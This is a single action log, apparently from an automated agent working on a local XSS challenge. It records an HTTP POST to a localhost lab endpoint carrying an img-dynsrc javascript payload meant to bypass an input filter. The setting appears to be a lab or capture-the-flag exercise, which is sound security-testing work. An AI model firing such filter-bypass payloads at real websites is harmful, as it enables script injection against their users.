# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test img dynsrc vector without on* prefix or quotes","directly_call_identifier":"xss_img_dynsrc_ie_vector","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"alert","method":"POST","post-params":"solution=\u003cimg src=x dynsrc=javascript:alert(XSS)\u003e","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32785/xss25"},"identifier":"xss_img_dynsrc_ie_vector","next_movements":[{"id":"xss_bypass_attempt","op":"doing"}]}
```

